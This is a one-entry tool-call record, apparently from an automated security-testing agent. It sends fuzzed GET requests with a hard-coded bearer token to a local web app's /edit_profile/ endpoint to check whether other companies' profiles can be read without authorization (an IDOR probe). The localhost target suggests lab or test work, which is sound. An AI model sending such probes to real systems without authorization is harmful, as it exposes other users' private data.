# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"读取其他公司的资料编辑页，确认对象 ID 可越权访问及原值","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":2,"fuzztag":true,"headers":{"Cookie":"access_token=\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwiZXhwIjoxNzk2MzY2ODkzfQ.6_0xzTqgf0k7doCHXjU9-NeeTw5el98oEkB79xT-k7I\""},"max-requests":3,"method":"GET","save-packet":false,"timeout":10,"url":"http://127.0.0.1:33051/edit_profile/{{int(2-3)}}"},"identifier":"read_other_profiles"}
```

